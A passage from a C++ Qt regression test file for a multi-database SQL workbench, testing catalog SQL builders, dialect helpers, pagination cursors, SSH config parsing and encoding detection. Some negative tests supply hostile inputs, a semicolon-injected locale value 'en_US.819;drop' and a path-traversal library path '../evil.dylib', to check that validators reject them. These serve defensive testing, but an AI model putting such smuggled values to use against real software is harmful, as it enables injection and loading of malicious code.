            QStringLiteral("CREATE VIEW v AS SELECT a FROM t"));
        QVERIFY(starView.compatibleWithCreateOrReplace);
    }

    // Regression AE8 & AE9: Trailing extra width clamps to maxExtra and handles negative inputs
    {
        QCOMPARE(quesail::ui::computeTrailingColumnExtraWidth(10, 500, 24, 120), 120);
        QCOMPARE(quesail::ui::computeTrailingColumnExtraWidth(-5, -10, -1, 50), 0);
    }
}

void WorkbenchRegressionTest::testSprintAFFeatures() {
    // AF1: Oracle sequences catalog query
    {
        QCOMPARE(quesail::oracleSequencesCatalogSql(QString()),
                 QStringLiteral("SELECT sequence_name, min_value, max_value, increment_by, last_number, "
                                "cache_size, cycle_flag, order_flag FROM USER_SEQUENCES ORDER BY sequence_name"));
        const QString allSeq = quesail::oracleSequencesCatalogSql(QStringLiteral("hr'app"));
        QVERIFY(allSeq.contains(QStringLiteral("ALL_SEQUENCES")));
        QVERIFY(allSeq.contains(QStringLiteral("UPPER('hr''app')")));
    }

    // AF2: Doris/StarRocks table sizes catalog SQL & human-size parser
    {
        const QString sql = quesail::dorisTableSizesCatalogSql(QStringLiteral("analytics"));
        QVERIFY(sql.contains(QStringLiteral("information_schema.TABLES")));
        QVERIFY(sql.contains(QStringLiteral("'analytics'")));
        QVERIFY(sql.contains(QStringLiteral("BASE TABLE")));

        const auto mb = quesail::parseDorisTableSizeBytes(QStringLiteral("12.5 MB"));
        QVERIFY(mb.has_value());
        QCOMPARE(*mb, static_cast<qint64>(13107200));
        const auto gb = quesail::parseDorisTableSizeBytes(QStringLiteral("2G"));
        QVERIFY(gb.has_value());
        QCOMPARE(*gb, static_cast<qint64>(2LL * 1024 * 1024 * 1024));
    }

    // AF3: Informix UTF-8 codeset locale properties
    {
        const auto props = quesail::buildInformixLocaleProperties(QStringLiteral("en_US.57372"));
        QVERIFY(props.enableGlu);
        QCOMPARE(props.clientLocale, QStringLiteral("en_US.57372"));
        QCOMPARE(props.newCodeset, QStringLiteral("UTF8,8859-1,819"));
        const QString suffix = quesail::formatInformixLocaleJdbcSuffix(props);
        QVERIFY(suffix.contains(QStringLiteral("DB_LOCALE=en_US.57372")));
        QVERIFY(suffix.contains(QStringLiteral("CLIENT_LOCALE=en_US.57372")));
        QVERIFY(suffix.contains(QStringLiteral("GL_USEGLU=1")));
        QVERIFY(suffix.contains(QStringLiteral("NEWCODESET=UTF8,8859-1,819")));
    }

    // AF4: Data compare sync SQL dialect batch formatting
    {
        const QStringList stmts{
            QStringLiteral("UPDATE t SET v = 1 WHERE id = 1;;"),
            QStringLiteral("DELETE FROM t WHERE id = 2;")
        };
        const QString oracleBatch = quesail::formatDataCompareBatchSql(quesail::DatabaseKind::Oracle, stmts, true);
        QVERIFY(oracleBatch.startsWith(QStringLiteral("BEGIN\n")));
        QVERIFY(oracleBatch.contains(QStringLiteral("UPDATE t SET v = 1 WHERE id = 1;")));
        QVERIFY(!oracleBatch.contains(QStringLiteral(";;")));
        QVERIFY(oracleBatch.endsWith(QStringLiteral("COMMIT;\nEND;")));

        const QString mssqlBatch = quesail::formatDataCompareBatchSql(quesail::DatabaseKind::SQLServer, stmts, true);
        QVERIFY(mssqlBatch.startsWith(QStringLiteral("BEGIN TRANSACTION;")));
        QVERIFY(mssqlBatch.endsWith(QStringLiteral("COMMIT TRANSACTION;")));

        const QString mysqlBatch = quesail::formatDataCompareBatchSql(quesail::DatabaseKind::MySQL, stmts, true);
        QVERIFY(mysqlBatch.startsWith(QStringLiteral("START TRANSACTION;")));
    }

    // AF5: SQLite missing virtual table module diagnosis & extension path check
    {
        const auto hint = quesail::diagnoseSqliteMissingModuleError(
            QStringLiteral("SQL logic error: no such module: vec0"));
        QVERIFY(hint.detected);
        QCOMPARE(hint.moduleName, QStringLiteral("vec0"));
        QCOMPARE(hint.suggestedExtension, QStringLiteral("sqlite-vec"));
        QVERIFY(quesail::validateSqliteExtensionPath(QStringLiteral("/opt/sqlite/vec0.dylib")));
        QVERIFY(quesail::validateSqliteExtensionPath(QStringLiteral("/usr/lib/mod_spatialite.so")));
    }

    // AF6: Opaque query pagination cursor round-trip
    {
        quesail::QueryPaginationCursor cursor;
        cursor.queryFingerprint = QStringLiteral("sha256:abc123");
        cursor.offset = 5000;
        cursor.pageSize = 250;
        cursor.sortKey = QStringLiteral("created_at");
        cursor.lastKeyValue = QStringLiteral("2026-12-14T01:02:03Z");

        const QString token = quesail::encodeQueryPaginationCursor(cursor);
        QVERIFY(token.startsWith(QStringLiteral("qcur_v1_")));
        const auto decoded = quesail::decodeQueryPaginationCursor(token);
        QVERIFY(decoded.has_value());
        QCOMPARE(decoded->queryFingerprint, cursor.queryFingerprint);
        QCOMPARE(decoded->offset, static_cast<qint64>(5000));
        QCOMPARE(decoded->pageSize, 250);
        QCOMPARE(decoded->sortKey, cursor.sortKey);
        QCOMPARE(decoded->lastKeyValue, cursor.lastKeyValue);
    }

    // AF7: Script variable declaration & multi-result inline edit safety guard
    {
        const QString tsql = QStringLiteral("DECLARE @so_num VARCHAR(32) = 'SO100';\nSELECT * FROM orders WHERE so_num = @so_num;");
        QVERIFY(quesail::containsScriptVariableDeclarations(quesail::DatabaseKind::SQLServer, tsql));
        QString reason;
        QVERIFY(!quesail::canInlineEditQueryResult(quesail::DatabaseKind::SQLServer, tsql, 1, &reason));
        QVERIFY(!reason.isEmpty());

        QVERIFY(quesail::canInlineEditQueryResult(
            quesail::DatabaseKind::SQLServer,
            QStringLiteral("SELECT id, name FROM users WHERE status = 'active'"),
            1));
    }

    // AF8: Type-aware grid comparator (handles Oracle high-precision NUMBER strings)
    {
        QCOMPARE(quesail::compareGridSortValues(
                     QVariant(QStringLiteral("10")), QVariant(QStringLiteral("2")), QStringLiteral("NUMBER(18)")),
                 1);
        QCOMPARE(quesail::compareGridSortValues(
                     QVariant(QStringLiteral("999999999999999999999999999991")),
                     QVariant(QStringLiteral("999999999999999999999999999992")),
                     QStringLiteral("NUMBER(38)")),
                 -1);
        QCOMPARE(quesail::compareGridSortValues(
                     QVariant(), QVariant(QStringLiteral("1")), QStringLiteral("NUMBER"), true),
                 1);
        QCOMPARE(quesail::compareGridSortValues(
                     QVariant(), QVariant(QStringLiteral("1")), QStringLiteral("NUMBER"), false),
                 -1);
    }

    // AF9: National varchar type adaptation
    {
        QCOMPARE(quesail::adaptNationalVarcharType(
                     quesail::DatabaseKind::SQLServer, quesail::DatabaseKind::Oracle, QStringLiteral("NVARCHAR(50)")),
                 QStringLiteral("NVARCHAR2(50)"));
        QCOMPARE(quesail::adaptNationalVarcharType(
                     quesail::DatabaseKind::SQLServer, quesail::DatabaseKind::Oracle, QStringLiteral("NVARCHAR(MAX)")),
                 QStringLiteral("NCLOB"));
        QCOMPARE(quesail::adaptNationalVarcharType(
                     quesail::DatabaseKind::Oracle, quesail::DatabaseKind::PostgreSQL, QStringLiteral("NVARCHAR2(120)")),
                 QStringLiteral("VARCHAR(120)"));
    }

    // AF10: Per-table sort order & value-panel word-wrap persistence
    {
        const QString testKey = QStringLiteral("sprint_af_test_connection/public.users");
        const auto cleanup = qScopeGuard([&] { quesail::ui::resetTableViewPreferences(testKey); });
        quesail::ui::TableViewPreferences prefs;
        prefs.sortColumn = 3;
        prefs.sortOrder = Qt::DescendingOrder;
        prefs.valuePanelWordWrap = false;
        quesail::ui::saveTableViewPreferences(testKey, prefs);

        const auto loaded = quesail::ui::loadTableViewPreferences(testKey);
        QCOMPARE(loaded.sortColumn, 3);
        QCOMPARE(loaded.sortOrder, Qt::DescendingOrder);
        QCOMPARE(loaded.valuePanelWordWrap, false);
    }
}

void WorkbenchRegressionTest::testSprintAFBugFixesAndRegressions() {
    // Regression AF1 & AF2: Empty inputs and malformed sizes reject cleanly
    {
        QVERIFY(quesail::oracleSequencesCatalogSql(QStringLiteral("  "), false).isEmpty());
        QVERIFY(quesail::dorisTableSizesCatalogSql(QStringLiteral("   ")).isEmpty());
        QVERIFY(!quesail::parseDorisTableSizeBytes(QStringLiteral("-5 MB")).has_value());
        QVERIFY(!quesail::parseDorisTableSizeBytes(QStringLiteral("12 ZB")).has_value());
    }

    // Regression AF3: Non-UTF-8 Informix locale does not enable GLU unexpectedly
    {
        const auto props = quesail::buildInformixLocaleProperties(QStringLiteral("en_US.819;drop"));
        QVERIFY(!props.enableGlu);
        QVERIFY(!props.dbLocale.contains(QLatin1Char(';')));
    }

    // Regression AF4: Empty statement list returns empty SQL batch
    {
        QVERIFY(quesail::formatDataCompareBatchSql(quesail::DatabaseKind::Oracle, {QString(), QStringLiteral(";")}).isEmpty());
    }

    // Regression AF5: Extension path rejects path traversal and non-library files
    {
        QString reason;
        QVERIFY(!quesail::validateSqliteExtensionPath(QStringLiteral("/opt/plugins/../evil.dylib"), &reason));
        QVERIFY(!reason.isEmpty());
        QVERIFY(!quesail::validateSqliteExtensionPath(QStringLiteral("/tmp/script.sh")));
    }

    // Regression AF6: Malformed/tampered pagination tokens return nullopt
    {
        QVERIFY(!quesail::decodeQueryPaginationCursor(QStringLiteral("bad_token")).has_value());
        QVERIFY(!quesail::decodeQueryPaginationCursor(QStringLiteral("qcur_v1_!!!notbase64!!!")).has_value());
        QVERIFY(!quesail::decodeQueryPaginationCursor(QStringLiteral("qcur_v2_e30")).has_value());
    }

    // Regression AF7: String literals mentioning DECLARE @x do not trigger script-variable block; multi-result does
    {
        const QString literalOnly = QStringLiteral("SELECT 'DECLARE @x INT' AS note FROM dual;");
        QVERIFY(!quesail::containsScriptVariableDeclarations(quesail::DatabaseKind::SQLServer, literalOnly));
        QVERIFY(quesail::canInlineEditQueryResult(quesail::DatabaseKind::SQLServer, literalOnly, 1));
        QVERIFY(!quesail::canInlineEditQueryResult(quesail::DatabaseKind::SQLServer, literalOnly, 2));
    }

    // Regression AF8 & AF9: Unrelated types stay unchanged and negative numbers sort before positives
    {
        QCOMPARE(quesail::adaptNationalVarcharType(
                     quesail::DatabaseKind::MySQL, quesail::DatabaseKind::Oracle, QStringLiteral("BIGINT")),
                 QStringLiteral("BIGINT"));
        QCOMPARE(quesail::compareGridSortValues(
                     QVariant(QStringLiteral("-10")), QVariant(QStringLiteral("-2")), QStringLiteral("DECIMAL(10,2)")),
                 -1);
    }

    // Regression AF10: Empty key returns defaults cleanly
    {
        const auto def = quesail::ui::loadTableViewPreferences(QStringLiteral("   "));
        QCOMPARE(def.sortColumn, -1);
        QCOMPARE(def.sortOrder, Qt::AscendingOrder);
        QCOMPARE(def.valuePanelWordWrap, true);
    }
}

void WorkbenchRegressionTest::testSprintAGFeatures() {
    // AG1: SQLite safe rebuild temp table name & cleanup SQL
    {
        const QString tempName = quesail::sqliteSafeRebuildTempTableName(
            QStringLiteral("users"), {QStringLiteral("__quesail_rebuild_users_1")});
        QCOMPARE(tempName, QStringLiteral("__quesail_rebuild_users_2"));
        QCOMPARE(quesail::sqliteRebuildCleanupSql(tempName),
                 QStringLiteral("DROP TABLE IF EXISTS \"__quesail_rebuild_users_2\";"));
    }

    // AG2: Fast approximate row count queries across dialects
    {
        quesail::CatalogNode node;
        node.schema = QStringLiteral("app");
        node.object = QStringLiteral("events");

        const auto my = quesail::buildFastRowCountQuerySql(quesail::DatabaseKind::MySQL, node);
        QVERIFY(my.approximate);
        QVERIFY(my.sql.contains(QStringLiteral("information_schema.TABLES")));

        const auto pg = quesail::buildFastRowCountQuerySql(quesail::DatabaseKind::PostgreSQL, node);
        QVERIFY(pg.approximate);
        QVERIFY(pg.sql.contains(QStringLiteral("pg_class")));

        const auto sq = quesail::buildFastRowCountQuerySql(quesail::DatabaseKind::SQLite, node);
        QVERIFY(!sq.approximate);
        QVERIFY(sq.sql.contains(QStringLiteral("COUNT(*)")));
    }

    // AG3: Oracle XMLTYPE / CLOB safe text projection wrapper
    {
        QCOMPARE(quesail::oracleSafeSelectColumnExpr(QStringLiteral("\"PAYLOAD\""), QStringLiteral("XMLTYPE"), 2000),
                 QStringLiteral("SUBSTR(XMLSERIALIZE(CONTENT \"PAYLOAD\" AS CLOB), 1, 2000)"));
        QCOMPARE(quesail::oracleSafeSelectColumnExpr(QStringLiteral("\"NOTES\""), QStringLiteral("CLOB"), 1024),
                 QStringLiteral("DBMS_LOB.SUBSTR(\"NOTES\", 1024, 1)"));
        QCOMPARE(quesail::oracleSafeSelectColumnExpr(QStringLiteral("\"ID\""), QStringLiteral("NUMBER(10)"), 1024),
                 QStringLiteral("\"ID\""));
    }

    // AG4: Agent saved-credential empty-password guard
    {
        quesail::ConnectionProfile saved;
        saved.driver = quesail::DatabaseKind::MySQL;
        saved.savePassword = true;
        saved.password.clear();
        QString reason;
        QVERIFY(!quesail::validateAgentConnectionCredentials(saved, &reason));
        QVERIFY(!reason.isEmpty());

        quesail::ConnectionProfile pwLess = saved;
        pwLess.savePassword = false;
        pwLess.credentialSource = quesail::CredentialSource::Passwordless;
        QVERIFY(quesail::validateAgentConnectionCredentials(pwLess));
    }

    // AG5: MCP query structuredContent envelope
    {
        quesail::QueryResult qr;
        qr.columns << QStringLiteral("id") << QStringLiteral("name");
        qr.columnTypes << QStringLiteral("INT") << QStringLiteral("TEXT");
        qr.rows << QVector<QVariant>{1, QStringLiteral("alpha")}
                << QVector<QVariant>{2, QStringLiteral("beta")}
                << QVector<QVariant>{3, QStringLiteral("gamma")};
        qr.elapsedMs = 17;

        const QJsonObject sc = quesail::buildMcpQueryStructuredContent(
            qr, QStringLiteral("qcur_v1_next"), 2);
        QCOMPARE(sc.value(QStringLiteral("rowCount")).toInt(), 3);
        QCOMPARE(sc.value(QStringLiteral("returnedRows")).toInt(), 2);
        QCOMPARE(sc.value(QStringLiteral("truncated")).toBool(), true);
        QCOMPARE(sc.value(QStringLiteral("hasMore")).toBool(), true);
        QCOMPARE(sc.value(QStringLiteral("nextCursor")).toString(), QStringLiteral("qcur_v1_next"));
        QCOMPARE(sc.value(QStringLiteral("rows")).toArray().size(), 2);
    }

    // AG6: SQL Server exact routine definition lookup (prevents prefix collision)
    {
        const QString sql = quesail::sqlServerRoutineDefinitionSql(QStringLiteral("dbo"), QStringLiteral("F_GetEnumName1"));
        QVERIFY(sql.contains(QStringLiteral("sys.sql_modules")));
        QVERIFY(sql.contains(QStringLiteral("o.name = N'F_GetEnumName1'")));
        QVERIFY(!sql.contains(QStringLiteral("LIKE"), Qt::CaseInsensitive));
    }

    // AG7: DML execution feedback message formatting
    {
        quesail::QueryResult ok;
        ok.affectedRows = 4;
        ok.elapsedMs = 12;
        QCOMPARE(quesail::formatDmlExecutionMessage(QStringLiteral("update"), ok),
                 QStringLiteral("UPDATE OK, 4 row(s) affected (12 ms)"));

        quesail::QueryResult err;
        err.error = QStringLiteral("permission denied");
        err.elapsedMs = 3;
        QCOMPARE(quesail::formatDmlExecutionMessage(QStringLiteral("delete"), err),
                 QStringLiteral("DELETE failed (3 ms): permission denied"));
    }

    // AG8: SQLark JSON import with plaintext password stripping
    {
        const QByteArray payload = R"({
            "connections": [
                {"name": "prod_dm", "type": "dm", "host": "10.0.0.8", "port": 5236, "database": "ERP", "user": "SYSDBA", "password": "secret!", "group": "Core"}
            ]
        })";
        QStringList warnings;
        const auto imported = quesail::parseSqlarkConnectionsJson(payload, &warnings);
        QCOMPARE(imported.size(), 1);
        QCOMPARE(imported.at(0).profile.driver, quesail::DatabaseKind::Dameng);
        QCOMPARE(imported.at(0).profile.port, 5236);
        QVERIFY(imported.at(0).profile.password.isEmpty());
        QVERIFY(!imported.at(0).profile.savePassword);
        QCOMPARE(imported.at(0).groupName, QStringLiteral("Core"));
        QVERIFY(!warnings.isEmpty());
    }

    // AG9: Adaptive fetch limits for multiple JSONB/LOB columns
    {
        quesail::QueryLimits base;
        base.maxRows = 1000;
        base.maxCellBytes = 64 * 1024;
        const auto safeLimits = quesail::computeAdaptiveFetchLimits(
            {QStringLiteral("INT"), QStringLiteral("JSONB"), QStringLiteral("JSONB"), QStringLiteral("JSONB")},
            base);
        QCOMPARE(safeLimits.maxRows, 100);
        QCOMPARE(safeLimits.maxCellBytes, 32 * 1024);

        const auto regularLimits = quesail::computeAdaptiveFetchLimits(
            {QStringLiteral("INT"), QStringLiteral("VARCHAR(64)")}, base);
        QCOMPARE(regularLimits.maxRows, 1000);
    }

    // AG10: Primary-screen window geometry clamping when external monitor detached
    {
        const QVector<QRect> screens{QRect(0, 0, 1440, 900)};
        const QRect offscreen(-2500, 120, 1200, 800);
        const QRect clamped = clampWindowGeometryToScreens(offscreen, screens, QSize(800, 560));
        QVERIFY(screens.at(0).contains(clamped));
        QCOMPARE(clamped.size(), QSize(1200, 800));
    }
}

void WorkbenchRegressionTest::testSprintAGBugFixesAndRegressions() {
    // Regression AG1 & AG2: Empty identifiers yield safe defaults or empty SQL
    {
        QVERIFY(quesail::sqliteRebuildCleanupSql(QStringLiteral("   ")).isEmpty());
        quesail::CatalogNode emptyNode;
        QVERIFY(quesail::buildFastRowCountQuerySql(quesail::DatabaseKind::MySQL, emptyNode).sql.isEmpty());
    }

    // Regression AG4 & AG6: SQLite requires no password; empty routine name yields empty SQL
    {
        quesail::ConnectionProfile sqlite;
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.savePassword = true;
        QVERIFY(quesail::validateAgentConnectionCredentials(sqlite));
        QVERIFY(quesail::sqlServerRoutineDefinitionSql(QStringLiteral("dbo"), QStringLiteral("  ")).isEmpty());
    }

    // Regression AG7 & AG8: Cancelled execution & malformed JSON return cleanly
    {
        quesail::QueryResult cancelled;
        cancelled.cancelled = true;
        cancelled.elapsedMs = 99;
        QCOMPARE(quesail::formatDmlExecutionMessage(QString(), cancelled),
                 QStringLiteral("SQL cancelled (99 ms)"));

        QStringList warnings;
        QVERIFY(quesail::parseSqlarkConnectionsJson(QByteArray("{not-json"), &warnings).isEmpty());
        QVERIFY(!warnings.isEmpty());
    }

    // Regression AG10: Oversized saved window shrinks to screen bounds
    {
        const QVector<QRect> screens{QRect(0, 0, 1280, 720)};
        const QRect oversized(20, 20, 3000, 2000);
        const QRect clamped = clampWindowGeometryToScreens(oversized, screens, QSize(800, 560));
        QVERIFY(clamped.width() <= 1280);
        QVERIFY(clamped.height() <= 720);
        QVERIFY(screens.at(0).contains(clamped));
    }
}

void WorkbenchRegressionTest::testSprintAHFeatures() {
    // AH1: YashanDB & Oracle dialect dump transaction / DROP TABLE IF EXISTS helpers
    {
        QCOMPARE(quesail::dialectDumpStartTransactionSql(quesail::DatabaseKind::YashanDb),
                 QStringLiteral("SET TRANSACTION READ ONLY"));
        QCOMPARE(quesail::dialectDumpStartTransactionSql(quesail::DatabaseKind::MySQL),
                 QStringLiteral("START TRANSACTION"));
        QCOMPARE(quesail::dialectDropTableIfExistsSql(quesail::DatabaseKind::YashanDb, QStringLiteral("\"HR\".\"USERS\"")),
                 QStringLiteral("DROP TABLE IF EXISTS \"HR\".\"USERS\";"));
        QVERIFY(quesail::dialectDropTableIfExistsSql(quesail::DatabaseKind::Oracle, QStringLiteral("\"HR\".\"USERS\""))
                    .contains(QStringLiteral("EXCEPTION WHEN OTHERS THEN IF SQLCODE != -942")));
    }

    // AH2: Dameng unquoted uppercase folding vs space quoting
    {
        QCOMPARE(quesail::formatIdentifierWithQuotingPolicy(
                     quesail::DatabaseKind::Dameng, QStringLiteral("abc"), false),
                 QStringLiteral("ABC"));
        QCOMPARE(quesail::formatIdentifierWithQuotingPolicy(
                     quesail::DatabaseKind::Dameng, QStringLiteral("first name"), false),
                 QStringLiteral("\"first name\""));
        QCOMPARE(quesail::formatIdentifierWithQuotingPolicy(
                     quesail::DatabaseKind::Dameng, QStringLiteral("abc"), true),
                 QStringLiteral("\"abc\""));
    }

    // AH3: DuckDB storage version mismatch diagnostics
    {
        const auto hint = quesail::diagnoseDuckDbVersionMismatch(
            QStringLiteral("IO Error: Trying to read a database file with version number 65, but we can only read version 64."));
        QVERIFY(hint.detected);
        QCOMPARE(hint.fileStorageVersion, QStringLiteral("65"));
        QCOMPARE(hint.supportedVersion, QStringLiteral("64"));
        QVERIFY(!hint.remediation.isEmpty());
    }

    // AH4: PostgreSQL SCRAM-SHA-256 detection & MySQL OK packet trailing NUL tolerance
    {
        QVERIFY(quesail::isPostgresScramAuthError(
            QStringLiteral("FATAL: authentication method 10 not supported (scram-sha-256)")));

        // MySQL OK packet: header=0x00, affected=2, last_id=7, status=0x0002, warnings=0x0000, info="ok" + trailing 0x00
        QByteArray okPacket;
        okPacket.append('\x00');
        okPacket.append('\x02');
        okPacket.append('\x07');
        okPacket.append('\x02');
        okPacket.append('\x00');
        okPacket.append('\x00');
        okPacket.append('\x00');
        okPacket.append("ok", 2);
        okPacket.append('\x00');

        quint64 rows = 0, lastId = 0;
        QString info;
        QVERIFY(quesail::parseMysqlOkPacketTolerant(okPacket, &rows, &lastId, &info));
        QCOMPARE(rows, static_cast<quint64>(2));
        QCOMPARE(lastId, static_cast<quint64>(7));
        QCOMPARE(info, QStringLiteral("ok"));

        // Empty info with an extra trailing 0x00 byte (cloud proxy quirk)
        QByteArray emptyInfoQuirk = QByteArray::fromHex("0000000200000000");
        QVERIFY(quesail::parseMysqlOkPacketTolerant(emptyInfoQuirk, &rows, &lastId, &info));
        QVERIFY(info.isEmpty());
    }

    // AH5: BOM / UTF-8 / UTF-16 / GB18030 text encoding detection
    {
        const QByteArray utf8Bom = QByteArray::fromHex("EFBBBF") + QByteArray("id,name\n");
        const auto d1 = quesail::detectTextEncoding(utf8Bom);
        QCOMPARE(d1.codecName, QStringLiteral("UTF-8"));
        QVERIFY(d1.hasBom);
        QCOMPARE(d1.bomLength, 3);

        const QByteArray utf16Le = QByteArray::fromHex("FFFE61006200");
        const auto d2 = quesail::detectTextEncoding(utf16Le);
        QCOMPARE(d2.codecName, QStringLiteral("UTF-16LE"));
        QVERIFY(d2.hasBom);

        // GBK/GB18030 bytes for "中文" (0xD6 0xD0 0xCE 0xC4) are invalid UTF-8
        const QByteArray gbkBytes = QByteArray::fromHex("D6D0CEC4");
        const auto d3 = quesail::detectTextEncoding(gbkBytes);
        QCOMPARE(d3.codecName, QStringLiteral("GB18030"));
        QVERIFY(!d3.hasBom);
    }

    // AH6: TDSQL-PG version recognition & PG10-safe PK query
    {
        QVERIFY(quesail::isTdsqlPgServerVersion(
            QStringLiteral("PostgreSQL 10.23 @ TBase_v5.21.10.4.2")));
        const QString pkSql = quesail::pgwirePrimaryKeyColumnsQuerySql(
            QStringLiteral("app"), QStringLiteral("orders"), true);
        QVERIFY(pkSql.contains(QStringLiteral("pg_index")));
        QVERIFY(pkSql.contains(QStringLiteral("indisprimary")));
    }

    // AH7: Unix timestamp multi-unit preview
    {
        const auto sec = quesail::formatUnixTimestampPreview(QVariant(static_cast<qint64>(1700000000)));
        QVERIFY(sec.valid);
        QCOMPARE(sec.unitLabel, QStringLiteral("seconds"));
        QVERIFY(sec.utcIso.startsWith(QStringLiteral("2023-11-14T22:13:20")));

        const auto ms = quesail::formatUnixTimestampPreview(QVariant(QStringLiteral("1700000000123")));
        QVERIFY(ms.valid);
        QCOMPARE(ms.unitLabel, QStringLiteral("milliseconds"));

        const auto us = quesail::formatUnixTimestampPreview(QVariant(static_cast<qint64>(1700000000123456LL)));
        QVERIFY(us.valid);
        QCOMPARE(us.unitLabel, QStringLiteral("microseconds"));
    }

    // AH8: Concurrent read-only query session policy
    {
        quesail::ConnectionProfile clickhouse;
        clickhouse.driver = quesail::DatabaseKind::ClickHouse;
        clickhouse.advanced.maxSessions = 6;
        QVERIFY(quesail::allowsConcurrentReadOnlyQueries(clickhouse, 2));
        QVERIFY(!quesail::allowsConcurrentReadOnlyQueries(clickhouse, 6));

        quesail::ConnectionProfile sqlite;
        sqlite.driver = quesail::DatabaseKind::SQLite;
        QVERIFY(!quesail::allowsConcurrentReadOnlyQueries(sqlite, 0));
    }

    // AH9: Athena Managed Query Results vs S3 output path validation
    {
        quesail::AthenaQueryResultsConfig managed;
        managed.managedQueryResults = true;
        managed.workgroup = QStringLiteral("analytics_wg");
        QVERIFY(quesail::validateAthenaQueryResultsConfig(managed));

        quesail::AthenaQueryResultsConfig unmanaged;
        unmanaged.managedQueryResults = false;
        unmanaged.s3OutputLocation = QStringLiteral("s3://my-athena-bucket/results/");
        QVERIFY(quesail::validateAthenaQueryResultsConfig(unmanaged));
    }

    // AH10: Bounded editor & ANSI-stripped terminal context for AI assistant
    {
        const QString term = QStringLiteral("\x1B[31mError line 1\x1B[0m\nFinal status line");
        const auto ctx = quesail::buildBoundedEditorAssistantContext(
            QStringLiteral("SELECT * FROM users;"),
            QStringLiteral("users"),
            QStringLiteral("app_db"),
            QStringLiteral("public"),
            term,
            256,
            256);
        QVERIFY(!ctx.truncated);
        QVERIFY(!ctx.terminalExcerpt.contains(QStringLiteral("\x1B")));
        QVERIFY(ctx.terminalExcerpt.contains(QStringLiteral("Final status line")));
    }
}

void WorkbenchRegressionTest::testSprintAHBugFixesAndRegressions() {
    // Regression AH1, AH2, AH3: Empty inputs / non-matching errors behave cleanly
    {
        QVERIFY(quesail::dialectDropTableIfExistsSql(quesail::DatabaseKind::MySQL, QStringLiteral("  ")).isEmpty());
        QVERIFY(quesail::formatIdentifierWithQuotingPolicy(quesail::DatabaseKind::Dameng, QString(), false).isEmpty());
        QVERIFY(!quesail::diagnoseDuckDbVersionMismatch(QStringLiteral("Connection refused")).detected);
        QVERIFY(!quesail::isPostgresScramAuthError(QStringLiteral("password authentication failed")));
    }

    // Regression AH4: ERR packet (0xFF) or truncated MySQL packet returns false
    {
        QByteArray errPacket = QByteArray::fromHex("FF1504");
        QVERIFY(!quesail::parseMysqlOkPacketTolerant(errPacket));
        QVERIFY(!quesail::parseMysqlOkPacketTolerant(QByteArray::fromHex("000102")));
    }

    // Regression AH7: Tiny integer IDs are not misclassified as 1970 timestamps
    {
        QVERIFY(!quesail::formatUnixTimestampPreview(QVariant(42)).valid);
        QVERIFY(!quesail::formatUnixTimestampPreview(QVariant(QStringLiteral("not-a-number"))).valid);
    }

    // Regression AH9 & AH10: Athena without S3/managed fails with reason; long SQL truncates cleanly
    {
        quesail::AthenaQueryResultsConfig bad;
        bad.managedQueryResults = false;
        bad.s3OutputLocation = QStringLiteral("http://not-s3/bucket");
        QString reason;
        QVERIFY(!quesail::validateAthenaQueryResultsConfig(bad, &reason));
        QVERIFY(!reason.isEmpty());

        const auto big = quesail::buildBoundedEditorAssistantContext(
            QString(1000, QLatin1Char('A')), QString(), QStringLiteral("d"), QStringLiteral("s"),
            QStringLiteral("HEAD_") + QString(1000, QLatin1Char('T')), 256, 256);
        QVERIFY(big.truncated);
        QCOMPARE(big.activeSql.size(), 256);
        QCOMPARE(big.terminalExcerpt.size(), 256);
        QVERIFY(!big.terminalExcerpt.contains(QStringLiteral("HEAD_")));
    }
}

void WorkbenchRegressionTest::testSprintAIFeatures() {
    // AI1: SQL Server DATETIME millisecond-rounding safe key predicate
    {
        QCOMPARE(quesail::formatSqlServerDateTimeKeyPredicate(
                     QStringLiteral("[created_at]"),
                     QStringLiteral("2026-12-14T07:45:00.123"),
                     QStringLiteral("DATETIME")),
                 QStringLiteral("[created_at] = CAST('2026-12-14T07:45:00.123' AS DATETIME)"));
        QCOMPARE(quesail::formatSqlServerDateTimeKeyPredicate(
                     QStringLiteral("[updated_at]"),
                     QStringLiteral("2026-12-14T07:45:00.1234567"),
                     QStringLiteral("DATETIME2(7)")),
                 QStringLiteral("[updated_at] = CAST('2026-12-14T07:45:00.1234567' AS DATETIME2)"));
    }

    // AI2: PostgreSQL sequence setval SQL with explicit is_called
    {
        QCOMPARE(quesail::buildPostgresSequenceSetValueSql(
                     QStringLiteral("billing"), QStringLiteral("invoice_seq"), 5, true),
                 QStringLiteral("SELECT setval('\"billing\".\"invoice_seq\"', 5, true);"));
        QCOMPARE(quesail::buildPostgresSequenceSetValueSql(
                     QString(), QStringLiteral("seq1"), 1, false),
                 QStringLiteral("SELECT setval('\"public\".\"seq1\"', 1, false);"));
    }

    // AI3: OpenSSH ~/.ssh/config parser (ignores wildcards, expands ~/ identity path)
    {
        const QString cfg = QStringLiteral(
            "# comment\n"
            "Host prod-db\n"
            "  HostName 10.20.30.40\n"
            "  User ops\n"
            "  Port 2222\n"
            "  IdentityFile ~/.ssh/id_ed25519\n"
            "  ProxyJump bastion\n"
            "Host *\n"
            "  ServerAliveInterval 60\n");
        const auto entries = quesail::parseOpenSshConfigText(cfg);
        QCOMPARE(entries.size(), 1);
        QCOMPARE(entries.at(0).alias, QStringLiteral("prod-db"));
        QCOMPARE(entries.at(0).hostName, QStringLiteral("10.20.30.40"));
        QCOMPARE(entries.at(0).user, QStringLiteral("ops"));
        QCOMPARE(entries.at(0).port, 2222);
        QCOMPARE(entries.at(0).proxyJump, QStringLiteral("bastion"));
        QVERIFY(!entries.at(0).identityFile.startsWith(QLatin1Char('~')));
    }

    // AI4: Custom SSH agent socket (1Password / custom socket) & env fallback
    {
        const QString onePassword = quesail::resolveSshAgentSocketPath(
            QStringLiteral("~/Library/Group Containers/2BUA8C4S2C.com.1password/t/agent.sock"),
            QStringLiteral("/tmp/ssh-fallback.sock"));
        QVERIFY(!onePassword.startsWith(QLatin1Char('~')));
        QVERIFY(onePassword.endsWith(QStringLiteral("/agent.sock")));

        QCOMPARE(quesail::resolveSshAgentSocketPath(QString(), QStringLiteral("/tmp/ssh-fallback.sock")),
                 QStringLiteral("/tmp/ssh-fallback.sock"));
    }

    // AI5: macOS Local Network block, TLS PKIX trust & Oracle unclean shutdown diagnostics
    {
        QVERIFY(quesail::isMacOsLocalNetworkBlockedError(
            QStringLiteral("connect failed: No route to host (errno 65)")));
        QVERIFY(quesail::isTlsCertificateTrustError(
            QStringLiteral("SQL Error [HY000]: PKIX path building failed: SunCertPathBuilderException")));
